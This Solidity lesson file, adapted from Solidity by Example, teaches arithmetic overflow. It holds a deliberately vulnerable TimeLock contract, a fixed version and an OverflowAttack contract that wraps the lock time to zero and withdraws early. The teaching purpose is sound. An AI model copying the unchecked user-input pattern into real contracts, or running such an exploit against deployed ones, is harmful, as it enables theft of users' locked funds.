// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/**
 * @title Lesson 02 - Arithmetic Overflow and Underflow
 * @notice Adapted from Solidity by Example (https://solidity-by-example.org/hacks/overflow/), MIT.
 *
 * WARNING: TimeLock is INTENTIONALLY VULNERABLE. Do not deploy it.
 *
 * BACKGROUND
 *   Before Solidity 0.8, integers silently wrapped around:
 *     uint8(255) + 1 == 0     uint8(0) - 1 == 255
 *   Since 0.8 the compiler adds overflow checks and reverts instead.
 *   BUT code inside `unchecked { ... }` (often added to save gas) wraps exactly
 *   like old Solidity - and that is where modern overflow bugs live.
 *
 * THE BUG
 *   increaseLockTime() adds a user-controlled number inside `unchecked`.
 *
 * THE ATTACK
 *   Pass x = 2**256 - lockTime. Then lockTime + x == 2**256 == 0 (wraps),
 *   so the lock is gone and the attacker can withdraw immediately.
 *
 * THE FIX (TimeLockFixed)
 *   Only use `unchecked` when you can PROVE the math cannot overflow
 *   (for example, `i++` in a bounded loop). Never around user input.
 */

contract TimeLock {
    mapping(address => uint256) public balances;
    mapping(address => uint256) public lockTime;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
        lockTime[msg.sender] = block.timestamp + 1 weeks;
    }

    function increaseLockTime(uint256 _secondsToIncrease) public {
        // BUG: user-controlled value inside unchecked
        unchecked {
            lockTime[msg.sender] += _secondsToIncrease;
        }
    }

    function withdraw() public {
        require(balances[msg.sender] > 0, "Insufficient funds");
        require(block.timestamp > lockTime[msg.sender], "Lock time not expired");

        uint256 amount = balances[msg.sender];
        balances[msg.sender] = 0;

        (bool sent,) = msg.sender.call{value: amount}("");
        require(sent, "Failed to send Ether");
    }
}

contract TimeLockFixed {
    mapping(address => uint256) public balances;
    mapping(address => uint256) public lockTime;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
        lockTime[msg.sender] = block.timestamp + 1 weeks;
    }

    function increaseLockTime(uint256 _secondsToIncrease) public {
        lockTime[msg.sender] += _secondsToIncrease; // checked: reverts on overflow
    }

    function withdraw() public {
        require(balances[msg.sender] > 0, "Insufficient funds");
        require(block.timestamp > lockTime[msg.sender], "Lock time not expired");

        uint256 amount = balances[msg.sender];
        balances[msg.sender] = 0;

        (bool sent,) = msg.sender.call{value: amount}("");
        require(sent, "Failed to send Ether");
    }
}

interface ITimeLock {
    function deposit() external payable;
    function lockTime(address) external view returns (uint256);
    function increaseLockTime(uint256) external;
    function withdraw() external;
}

contract OverflowAttack {
    ITimeLock public immutable timeLock;

    constructor(address _timeLock) {
        timeLock = ITimeLock(_timeLock);
    }

    receive() external payable {}

    function attack() external payable {
        timeLock.deposit{value: msg.value}();

        // x such that lockTime + x == 2**256 == 0 (mod 2**256)
        uint256 x;
        unchecked {
            x = type(uint256).max + 1 - timeLock.lockTime(address(this));
        }
        timeLock.increaseLockTime(x);
        timeLock.withdraw();
    }
}
